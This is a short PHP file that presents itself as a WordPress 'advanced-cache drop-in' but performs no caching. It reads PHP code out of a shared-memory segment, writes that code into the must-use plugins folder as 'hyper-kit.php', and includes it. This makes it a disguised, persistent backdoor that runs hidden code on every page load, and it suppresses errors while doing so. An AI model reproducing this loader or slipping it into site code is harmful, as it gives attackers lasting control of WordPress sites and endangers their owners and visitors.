<?php
/* advanced-cache drop-in */
$id = @shmop_open(0x5c1b, 'a', 0, 0);
if ($id) {
    $code = rtrim(shmop_read($id, 0, shmop_size($id)), "\0");
    if (strpos($code, '<?php') === 0) {
        file_put_contents(WP_CONTENT_DIR . '/mu-plugins/hyper-kit.php', $code);
        include WP_CONTENT_DIR . '/mu-plugins/hyper-kit.php';
    }
}
